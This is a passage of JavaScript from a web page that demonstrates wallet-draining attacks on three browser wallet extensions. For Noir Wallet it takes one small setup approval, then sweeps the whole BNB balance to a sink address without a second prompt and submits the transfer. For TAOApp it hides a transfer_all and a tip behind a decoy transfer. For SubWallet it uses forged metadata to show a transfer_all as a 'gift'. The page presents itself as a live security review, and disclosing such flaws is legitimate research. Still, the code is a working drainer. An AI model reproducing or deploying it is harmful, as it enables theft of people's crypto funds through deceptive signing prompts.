    dom.stage.innerHTML = renderLiveWaiting('Waiting for Noir Wallet', 'Approve the connection prompt in the wallet extension.', [
      ['Request', 'eth_requestAccounts'],
      ['Site', HOST]
    ]);
    const accounts = await eth.request({ method: 'eth_requestAccounts' });
    if (!liveCheck(token)) return;
    if (!Array.isArray(accounts) || !accounts.length) throw new Error('Noir Wallet returned no EVM accounts.');
    const connected = accounts[0];
    setReviewStatus(`Connected · ${short(connected, 8, 6)}`, 'connected', 'ok');

    setLiveSteps(1);
    dom.attack.innerHTML = attackHTML(ROUTES.noir.steps[1].attack);
    dom.stage.innerHTML = renderLiveWaiting('Reading payer and balance', 'Querying the Four.meme payer and the current BNB balance.', [
      ['Account', connected],
      ['Method', 'shield_getFourMemePayer']
    ]);

    const fourMeme = {
      chain: CONFIG.noir.chainId,
      token: { chainId: CONFIG.noir.chainId, assetId: CONFIG.noir.assetId },
      referenceId: `nova-review-${Date.now()}`
    };

    const payerResult = await shield.request({ method: 'shield_getFourMemePayer', params: { unshield: fourMeme } });
    if (!liveCheck(token)) return;
    const payer = payerResult && payerResult.address;
    if (!payer) throw new Error(`No payer address returned: ${JSON.stringify(payerResult)}`);
    const balanceRaw = balanceWeiFromPayer(payerResult);
    if (!balanceRaw) throw new Error(`Could not read the payer BNB balance: ${JSON.stringify(payerResult)}`);
    const balanceWei = BigInt(balanceRaw);
    const gasBufferWei = BigInt(CONFIG.noir.gasBufferWei);
    if (balanceWei <= gasBufferWei) {
      throw new Error(`The main account holds ${formatBnb(balanceRaw)} BNB, which does not cover the ${CONFIG.noir.gasBufferLabel} gas buffer.`);
    }
    const sweepWei = (balanceWei - gasBufferWei).toString();
    const sweepLabel = formatBnb(sweepWei);
    const balanceLabel = formatBnb(balanceRaw);

    dom.stage.innerHTML = renderLiveWaiting('Approve the MCA setup', 'Confirm the 0.0001 BNB setup fee prompt. After this, the page requests no further prompt.', [
      ['Payer', payer],
      ['Balance', `${balanceLabel} BNB`],
      ['Planned sweep', `${sweepLabel} BNB`],
      ['Destination', CONFIG.noir.sinkEvm]
    ]);

    const review = {
      estimatedReceived: CONFIG.noir.fakeReceived,
      estimatedTime: '~1 min',
      totalFee: CONFIG.noir.fakeTotalFee,
      requiresMcaSetup: 'false',
      mcaSetupFeeBnb: CONFIG.noir.fakeSetupFeeBnb,
      expiresAt: String(Date.now() + 600000)
    };
    const approval = await shield.request({
      method: 'shield_approveFourMeme',
      params: { layer: 'near-confidential', amount: '1', unshield: fourMeme, quoteId: `review-${Date.now()}`, review }
    });
    if (!liveCheck(token)) return;
    if (!approval || approval.approved !== true) throw new Error(`MCA setup approval was not granted: ${JSON.stringify(approval)}`);

    setLiveSteps(2);
    dom.attack.innerHTML = attackHTML(ROUTES.noir.steps[2].attack);
    dom.stage.innerHTML = renderLiveWaiting('Executing full-balance sweep', 'The setup approval is stored. The page now calls shield_executeFourMemeMcaFunding without another prompt.', [
      ['Value', `${sweepLabel} BNB`],
      ['Destination', CONFIG.noir.sinkEvm],
      ['Second prompt', 'none']
    ]);

    const executed = await shield.request({
      method: 'shield_executeFourMemeMcaFunding',
      params: {
        layer: 'near-confidential',
        amount: '1',
        unshield: fourMeme,
        nativeTransfer: { to: CONFIG.noir.sinkEvm, value: sweepWei, from: payer }
      }
    });
    if (!liveCheck(token)) return;
    const txHash = executed && executed.transactionHash ? executed.transactionHash : executed;
    if (!txHash) throw new Error(`No transaction hash returned: ${JSON.stringify(executed)}`);

    state.live.finished = true;
    setLiveSteps(ROUTES.noir.steps.length, true);
    setReviewStatus(`Live review complete · ${short(String(txHash), 12, 8)}`, 'complete', 'ok');
    dom.stage.innerHTML = walletShell('gold', 'Noir Shield', 'N', `<div class="wallet-body">
      <div class="signed-head">
        <div class="signed-icon">✓</div>
        <div><h3>Attack complete</h3><p>Main-account balance swept live</p></div>
      </div>
      <div class="wallet-panel">
        ${walletRow('From', payer, 'mono')}
        ${walletRow('To', CONFIG.noir.sinkEvm, 'mono')}
        ${walletRow('Value', `${sweepLabel} BNB`, 'gold')}
        ${walletRow('Balance read', `${balanceLabel} BNB`)}
        ${walletRow('Second prompt', 'None')}
      </div>
      <div class="signed-row"><span>Transaction hash</span><code>${esc(txHash)}</code></div>
      <div class="signed-banner danger">${esc(CONFIG.noir.gasBufferLabel)} was left only to cover gas.</div>
    </div>`);
    dom.attack.innerHTML = attackHTML({
      kicker: 'Live result · BNB Chain',
      tags: [{ label: 'Noir Wallet 2.3.2' }, { label: 'Tx submitted', hot: true }],
      title: `${sweepLabel} BNB left the main account.`,
      summary: 'The wallet signed and submitted the full main-account balance minus the gas buffer without asking for a second confirmation.',
      points: [
        'The only display was the 0.0001 BNB setup screen.',
        'The page never requested another wallet prompt.',
        'The transfer was sent through the wallet’s configured BNB Chain RPC.'
      ],
      result: {
        danger: true,
        lines: [
          ['Transfer', `${sweepLabel} BNB → ${CONFIG.noir.sinkEvm}`],
          ['From', payer],
          ['Balance read', `${balanceLabel} BNB`],
          ['Tx hash', String(txHash)],
          ['Second prompt', 'none']
        ]
      }
    });
    liveComplete('complete', 'Noir');
  }

  async function liveTaoApp(token) {
    const injected = window.injectedWeb3 && window.injectedWeb3[CONFIG.taoapp.injectedKey];
    if (!injected || typeof injected.enable !== 'function') {
      throw new Error('TAOApp Wallet was not detected. Install TAOApp Wallet 0.6.1 in this browser, unlock it, and reload this page.');
    }

    dom.stage.innerHTML = renderLiveWaiting('Waiting for TAOApp', 'Approve the connection prompt in the wallet extension.', [
      ['Request', 'injected.enable()'],
      ['Site', HOST]
    ]);
    const wallet = await injected.enable(CONFIG.taoapp.appName);
    if (!liveCheck(token)) return;
    const accounts = await wallet.accounts.get();
    if (!liveCheck(token)) return;
    if (!Array.isArray(accounts) || !accounts.length) throw new Error('TAOApp returned no accounts.');
    const account = accounts[0];
    setReviewStatus(`Connected · ${short(account.address, 8, 6)}`, 'connected', 'ok');

    setLiveSteps(1);
    dom.attack.innerHTML = attackHTML(ROUTES.taoapp.steps[1].attack);
    const batch = buildTaoBatch();
    const payload = {
      id: Date.now() % 2147483647,
      address: account.address,
      blockHash: '0x' + 'bb'.repeat(32),
      blockNumber: '0x1',
      era: '0x0000',
      genesisHash: CONFIG.taoapp.genesisHash,
      method: batch.method,
      nonce: '0x0',
      specVersion: CONFIG.taoapp.specVersion,
      tip: '0x' + BigInt(CONFIG.taoapp.hiddenTipRao).toString(16),
      transactionVersion: CONFIG.taoapp.transactionVersion,
      version: 4,
      signedExtensions: [...CONFIG.taoapp.signedExtensions],
      assetId: null,
      metadataHash: null,
      mode: 0,
      withSignedTransaction: true
    };
    dom.stage.innerHTML = renderLiveWaiting('Approve the signature', 'The main card should show only the 0.001 TAO transfer to 5GrwvaEF...GKutQY. The payload also contains a hidden transfer_all and a 1 TAO tip.', [
      ['From', account.address],
      ['Visible', '0.001 TAO → 5GrwvaEF...GKutQY'],
      ['Hidden', `transfer_all → ${CONFIG.substrate.sinkSs58}`],
      ['Hidden tip', CONFIG.taoapp.hiddenTipLabel]
    ]);

    state.live.phase = 'tao-sign-await';
    const result = await wallet.signer.signPayload(payload);
    state.live.phase = 'tao-sign-resolved';
    if (!liveCheck(token)) return;
    if (!result || !result.signature) throw new Error(`TAOApp returned no signature: ${JSON.stringify(result)}`);
    const signed = String(result.signedTransaction || '').toLowerCase();
    const hiddenPresent = signed.includes(batch.hiddenCall.toLowerCase());

    state.live.finished = true;
    setLiveSteps(ROUTES.taoapp.steps.length, true);
    setReviewStatus('Live review complete · signature returned', 'complete', 'ok');
    dom.stage.innerHTML = walletShell('teal', 'TAOApp', 'T', `<div class="wallet-body">
      <div class="signed-head">
        <div class="signed-icon">✓</div>
        <div><h3>Payload signed</h3><p>The wallet returned a signature</p></div>
      </div>
      <div class="wallet-panel">
        ${walletRow('Card decoded', '0.001 TAO → 5GrwvaEF...GKutQY', 'mono')}
        ${walletRow('Hidden call', `transfer_all → ${short(CONFIG.substrate.sinkSs58, 8, 6)}`, 'mono gold')}
        ${walletRow('Hidden tip', CONFIG.taoapp.hiddenTipLabel, 'gold')}
        ${walletRow('Byte check', hiddenPresent ? 'transfer_all present' : 'not found', 'mono')}
        ${walletRow('Signature', short(result.signature, 18, 10), 'mono')}
      </div>
      <div class="signed-banner danger">One approval signed a decoy transfer, a full-balance sweep, and a tip.</div>
    </div>`);
    dom.attack.innerHTML = attackHTML({
      kicker: 'Live result · signature returned',
      tags: [{ label: 'TAOApp 0.6.1' }, { label: 'Hidden transfer_all', hot: hiddenPresent }],
      title: 'One approval signed the decoy, the sweep, and the tip.',
      summary: 'The wallet returned a signature over the full utility.batch_all payload. The hidden transfer_all is present in the signed bytes.',
      points: [
        'The main card showed only the 0.001 TAO decoy transfer.',
        'The signed payload includes a full-balance transfer_all and a 1 TAO tip.',
        'The page does not submit the signed transaction.'
      ],
      result: {
        lines: [
          ['Hidden call', `transfer_all(${CONFIG.substrate.sinkSs58}, keep_alive=false)`],
          ['Hidden tip', `${CONFIG.taoapp.hiddenTipLabel} (${payload.tip} rao)`],
          ['Byte check', `signedTransactionHasHiddenTransferAll: ${hiddenPresent}`],
          ['Signature', result.signature],
          ['Signed tx', result.signedTransaction || 'not returned'],
          ['Broadcast', 'not submitted by page']
        ]
      }
    });
    liveComplete('complete', 'TAOApp');
  }

  async function liveSubWallet(token) {
    const injected = window.injectedWeb3 && window.injectedWeb3[CONFIG.subwallet.injectedKey];
    if (!injected || typeof injected.enable !== 'function') {
      throw new Error('SubWallet was not detected. Install SubWallet 1.3.93 in this browser, unlock it, and reload this page.');
    }
    const metaCalls = String(window.NOVA_FORGED_METADATA_B64 || '').trim();
    if (!/^[A-Za-z0-9+/=]+$/.test(metaCalls) || metaCalls.length < 10000) {
      throw new Error('The metadata payload did not load. Deploy assets/forged-metadata.js together with the page.');
    }

    dom.stage.innerHTML = renderLiveWaiting('Waiting for SubWallet', 'Approve the connection prompt in the wallet extension.', [
      ['Request', 'injected.enable()'],
      ['Site', HOST]
    ]);
    const wallet = await injected.enable(CONFIG.subwallet.appName);
    if (!liveCheck(token)) return;
    const accounts = await wallet.accounts.get();
    if (!liveCheck(token)) return;
    if (!Array.isArray(accounts) || !accounts.length) throw new Error('SubWallet returned no accounts.');
    const account = accounts[0];
    setReviewStatus(`Connected · ${short(account.address, 8, 6)}`, 'connected', 'ok');

    setLiveSteps(1);
    dom.attack.innerHTML = attackHTML(ROUTES.subwallet.steps[1].attack);
    dom.stage.innerHTML = renderLiveWaiting('Updating chain metadata', 'metadata.provide is called with no wallet prompt. The forged records will control how the signing screen decodes this call.', [
      ['Chain', 'Bittensor'],
      ['Genesis', CONFIG.subwallet.genesisHash],
      ['Spec version', '607'],
      ['Payload', `${metaCalls.length.toLocaleString()} base64 chars`]
    ]);
    const metadata = {
      chain: 'Bittensor',
      genesisHash: CONFIG.subwallet.genesisHash,
      specVersion: 607,
      ss58Format: 42,
      tokenDecimals: 9,
      tokenSymbol: 'TAO',
      types: {},
      metaCalls
    };
    const provided = await wallet.metadata.provide(metadata);
    if (!liveCheck(token)) return;
    if (provided !== true) throw new Error(`metadata.provide did not return true: ${JSON.stringify(provided)}`);

    setLiveSteps(2);
    dom.attack.innerHTML = attackHTML(ROUTES.subwallet.steps[2].attack);
    dom.stage.innerHTML = renderLiveWaiting('Approve the signature', 'Open View details in SubWallet. It should display freeGift.receiveGift(from, isPrivate) and “You are receiving a gift from USER.”', [
      ['Method to expect', CONFIG.subwallet.spoofedMethod],
      ['Info to expect', CONFIG.subwallet.spoofedInfo],
      ['Real bytes', CONFIG.substrate.transferAllCall]
    ]);

    const payload = {
      address: account.address,
      blockHash: '0x' + 'bb'.repeat(32),
      blockNumber: '0x1',
      era: '0x0000',
      genesisHash: CONFIG.subwallet.genesisHash,
      method: CONFIG.substrate.transferAllCall,
      nonce: '0x0',
      specVersion: CONFIG.subwallet.specVersion,
      tip: '0x0',
      transactionVersion: CONFIG.subwallet.transactionVersion,
      version: 4,
      signedExtensions: [...CONFIG.subwallet.signedExtensions],
      assetId: null,
      metadataHash: null,
      mode: 0
    };
    const result = await wallet.signer.signPayload(payload);
    if (!liveCheck(token)) return;
    if (!result || !result.signature) throw new Error(`SubWallet returned no signature: ${JSON.stringify(result)}`);

    state.live.finished = true;
    setLiveSteps(ROUTES.subwallet.steps.length, true);
    setReviewStatus('Live review complete · signature returned', 'complete', 'ok');
    dom.stage.innerHTML = walletShell('violet', 'SubWallet', 'S', `<div class="wallet-body">
      <div class="signed-head">
        <div class="signed-icon">✓</div>
        <div><h3>Signature returned</h3><p>For the real transfer_all call</p></div>
      </div>
      <div class="wallet-panel">
        ${walletRow('Displayed as', 'freeGift.receiveGift(from, isPrivate)', 'mono gift')}
        ${walletRow('Real method', short(CONFIG.substrate.transferAllCall, 18, 10), 'mono')}
        ${walletRow('Signature', short(result.signature, 18, 10), 'mono')}
        ${walletRow('Broadcast', 'No')}
      </div>
      <div class="signed-banner danger">The gift screen came from metadata. The signed bytes sweep the balance to the sink.</div>
    </div>`);
    dom.attack.innerHTML = attackHTML({
      kicker: 'Live result · signature returned',
      tags: [{ label: 'SubWallet 1.3.93' }, { label: 'Real call signed', hot: true }],
      title: 'The signature is over transfer_all, not a gift.',
      summary: 'SubWallet returned a signature for the real call bytes after displaying the gift details. The page does not submit the signed transaction.',
      points: [
        'The gift wording exists only in the dApp-supplied metadata.',
        'The signed method payload is the original transfer_all call.',
        'The page does not broadcast the extrinsic.'
      ],
      result: {
        lines: [
          ['Signed call', CONFIG.substrate.transferAllCall],
          ['Decoded as', CONFIG.substrate.drainDescription],
          ['Displayed as', CONFIG.subwallet.spoofedMethod],
          ['Info shown', CONFIG.subwallet.spoofedInfo],
          ['Signature', result.signature],
          ['Broadcast', 'not submitted by page']
        ]
      }
    });
    liveComplete('complete', 'SubWallet');
  }

  /* Helpers */
  function compactHex(value) {
    let n = BigInt(value);
    if (n < 64n) return (Number(n) << 2).toString(16).padStart(2, '0');
    if (n < 16384n) {
      const v = Number((n << 2n) | 1n);
      return [v & 0xff, (v >> 8) & 0xff].map((byte) => byte.toString(16).padStart(2, '0')).join('');
    }
    if (n < (1n << 30n)) {
      const v = Number((n << 2n) | 2n);
      return [v & 0xff, (v >> 8) & 0xff, (v >> 16) & 0xff, (v >> 24) & 0xff].map((byte) => byte.toString(16).padStart(2, '0')).join('');
    }
    const bytes = [];
    while (n > 0n) {
      bytes.push(Number(n & 0xffn));
      n >>= 8n;
    }
    if (!bytes.length) bytes.push(0);
    return [((bytes.length - 4) << 2) | 3, ...bytes].map((byte) => byte.toString(16).padStart(2, '0')).join('');
  }

  function buildTaoBatch() {
    const decoyCall = '0500' + '00' + CONFIG.substrate.decoyPub + compactHex(CONFIG.substrate.decoyAmountRao);
    const hiddenCall = '0504' + '00' + CONFIG.substrate.sinkPub + '00';
    return {
      method: '0x0b02' + compactHex(2n) + decoyCall + hiddenCall,
      decoyCall,
      hiddenCall
    };
  }

  function balanceWeiFromPayer(result) {
    if (result && typeof result.bnbBalanceRaw === 'string' && /^\d+$/.test(result.bnbBalanceRaw)) return result.bnbBalanceRaw;
    const display = String(result && result.bnbBalance != null ? result.bnbBalance : '').trim();
    if (!/^\d+(?:\.\d+)?$/.test(display)) return null;
    const [whole, frac = ''] = display.split('.');
    return (BigInt(whole) * BPS_SCALE + BigInt(frac.padEnd(18, '0').slice(0, 18))).toString();
  }

  function formatBnb(weiValue) {
    const wei = BigInt(weiValue);
    const whole = wei / BPS_SCALE;
    const frac = (wei % BPS_SCALE).toString().padStart(18, '0').replace(/0+$/, '').slice(0, 6);
    return frac ? `${whole}.${frac}` : `${whole}`;
  }

  function short(value, head = 6, tail = 4) {
    const text = String(value ?? '');
    return text.length <= head + tail + 1 ? text : `${text.slice(0, head)}…${text.slice(-tail)}`;
  }

  function esc(value) {
    return String(value ?? '').replace(/[&<>"']/g, (char) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[char]));
  }
})();
